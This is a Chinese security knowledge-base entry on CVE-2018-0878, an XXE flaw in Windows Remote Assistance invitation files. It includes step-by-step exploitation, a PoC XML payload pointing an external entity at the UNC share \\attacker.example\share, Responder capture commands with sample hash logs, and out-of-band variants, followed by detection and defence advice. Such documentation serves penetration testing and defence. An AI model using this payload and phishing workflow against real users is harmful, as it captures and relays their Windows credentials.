---
id: web-generic-xxe-remote-assistance-invitation-unc-responder-netntlmv2
title: Windows 远程协助邀请文件 XXE（CVE-2018-0878）：.msrcincident 外部实体指向 UNC 共享，触发 SMB 认证由 Responder 捕获 Net-NTLMv2 hash
type: scenario
domain: web
path: web/generic/xxe
technique: xxe-remote-assistance-invitation-unc-ntlm-capture
tags:
- xxe
- oob
- windows
- remote-assistance
- unc
- smb
- ntlm
- ntlmv2
- responder
- hash-capture
- cve-2018-0878
cve:
- CVE-2018-0878
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1413
  verified_at: '2026-12-20T07:59:39+08:00'
  notes: 已对照原文与图 19/15 核对 CVE-2018-0878 远程协助 .msrcincident XXE→UNC→Responder 捕获 Net-NTLMv2-SSP 的用户名(IE8Win7\admin)与 Requested Share；原文未给版本区间，affected_versions 留空。
url: /docs/web/generic/xxe/web-generic-xxe-remote-assistance-invitation-unc-responder-netntlmv2/
draft: false
kb_aliases:
- 远程协助 XXE
- .msrcincident XXE
- Windows Remote Assistance XXE
- 邀请文件 XXE
- CVE-2018-0878
- UNC 外部实体 NTLM
- XXE 窃取 Net-NTLMv2 hash
---

## 一句话结论

Windows 远程协助（Windows Remote Assistance）打开 `.msrcincident` 邀请文件时会解析其中 XML；解析器未禁用外部实体（CVE-2018-0878）时，在 DOCTYPE 里用 `<!ENTITY xxe SYSTEM "\\attacker\share">` 并把 `&xxe;` 放进正文，受害者打开该邀请文件后系统会去访问该 UNC 路径、向攻击者主机发起 SMB 认证，Responder 即可记录 `Net-NTLMv2-SSP` 用户名与挑战响应哈希，用于离线破解或 NTLM 中继。

## 原理

- `.msrcincident` 邀请文件本质是 XML（含 `<?xml version="1.0" encoding="ISO-8859-1"?>` 与 `<!DOCTYPE foo [ ... ]>`）。易受影响的 Windows 远程协助在解析它时允许 DTD 外部实体；`SYSTEM` 标识符可以是 `\\host\share` 这样的 UNC 路径。
- 解析器求值外部实体时会按该路径访问资源：Windows 先对 `host` 做名称解析（DNS/LLMNR/NBT-NS），再连 445 端口发起 SMB 协商；SMB 会话建立时用当前登录用户的凭据做 NTLM 认证。
- 攻击者在自己的机器上运行 Responder（伪装 SMB 服务）接收连接，回随机 Challenge，受害者系统回 `AUTHENTICATE` 消息（含用户名与用密码 hash 计算的响应）；Responder 记录 `NTLMv2-SSP Username`（如 `DOMAIN\user`）、`NTLMv2-SSP Hash` 以及 `Requested Share \\attacker\IPC$`。
- 即使邀请文件并非合法会话，远程协助报「Remote Assistance can't make the connection / The file could be corrupted」之类的错误也不影响：SMB 认证发生在 XML 解析阶段，哈希已经被捕获。
- 为什么成立：XXE 让客户端解析器代替攻击者发起网络请求，UNC 的目标指向攻击者主机时，系统为完成 SMB 认证会把 NTLM 挑战响应发给攻击者，相当于凭据外带；无需回显、无需目标主动回连任意端口，只要出站 SMB 可达。
- 该通道除 UNC 外还可用 `http://`、`ftp://`、`gopher://`、`ldap://` 等标识符把请求引到攻击者服务；也可指向 `\\host\C$\1.txt` 探测文件。

## 触发条件

- 目标 Windows 的运行远程协助组件存在该 XXE 缺陷（CVE-2018-0878，未安装修复补丁；演示环境为 Windows 7，Responder 记录用户名 `IE8Win7\admin`）。
- 攻击者能让受害者打开/处理恶意 `.msrcincident` 邀请文件（钓鱼附件、下载后双击等，需用户交互）。
- 受害者主机可出站到攻击者主机（SMB 445，或按所选协议可达），攻击者能运行 Responder（或自建可解析 NTLM 的服务）并看到日志。
- 目标侧外部实体解析被允许（未打补丁）。

## 利用步骤

1. 准备恶意邀请文件：新建 `.msrcincident` 文件，写入带外部实体的 XML（见 PoC），`SYSTEM` 指向攻击者服务器名/UNC 共享。
2. 攻击者运行 `sudo ./Responder.py -I eth0`（或 `python Responder.py -I eth0`），开启 SMB 等伪装服务。
3. 把文件发给受害者并诱导其双击/用远程协助打开。
4. 在 Responder 日志里读到 `[SMB] NTLMv2-SSP Username`、`NTLMv2-SSP Hash` 与 `Requested Share \\ATTACKER\IPC$`。
5. 离线破解（hashcat `-m 5600`）或中继到其他服务（NTLM relay）使用该哈希。

## PoC

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE foo [
<!ELEMENT foo ANY >
<!ENTITY xxe SYSTEM "\\attacker.example\share" >]>
<foo>&xxe;</foo>
```

```text
# 攻击者侧
sudo python Responder.py -I eth0

# 受害者打开邀请文件后 Responder 期望日志
[SMB] NTLMv2-SSP Username : VICTIM-PC\admin
[SMB] NTLMv2-SSP Hash     : admin::VICTIM-PC:...:...
[SMB] Requested Share     : \\ATTACKER.EXAMPLE\IPC$
```

说明：仅用于授权测试；`attacker.example` 替换为攻击者可控主机名（原文演示用自建域名指向攻击者 IP）。受害者端会看到远程协助连不上/文件损坏的报错。

## 变体与关联

- 通用盲 XXE 外部 DTD 外带（HTTP/FTP）：[[web-generic-xxe-oob-exfil]]；其它 OOB 标识符变体：`http://attacker/%data`、`ftp://attacker/%data`、`gopher://attacker/%data`、`ldap://attacker`、`\\attacker\C$\1.txt`。
- NTLM 捕获与利用：[[pentest-ad-responder-llmnr-nbtns-poison-netntlmv2-capture]]、[[pentest-ad-responder-smb-relay-multirelay-ntlmrelayx]]、[[pentest-ad-mssql-xp-dirtree-ntlm-stealer-responder-hash]]。
- 同类 Windows 组件 XXE：[[web-generic-xxe-msc-eventviewer-customview-import-oob-file-exfil]]（事件查看器导入自定义视图）。
- 变体：不运行 Responder 也可只观察 DNS/HTTP 回连确认 XXE；SMB 被拦可改 HTTP/FTP 标识符做数据外带。
- 边界：已打补丁、SMB 出站被封、受害者不打开文件、或解析器禁用外部实体时失效。

## 检测与防御

- 检测：终端/网络出现向陌生外部主机的 SMB（445）连接与 NTLM 协商；`.msrcincident` 等邀请文件内出现 `<!DOCTYPE`、`<!ENTITY`、`SYSTEM` 或异常 UNC 路径；远程协助进程异常报错日志；Responder 侧/IDS 识别 UNC 强制认证特征。
- 防御：安装修复 CVE-2018-0878 的补丁；出站防火墙限制 445 到内网，禁止访问外部 SMB；对不信任的邀请文件先检查 XML；启用 SMB 签名、限制 NTLM、开启凭据保护（Credential Guard）降低哈希可用性；警惕陌生邀请文件。
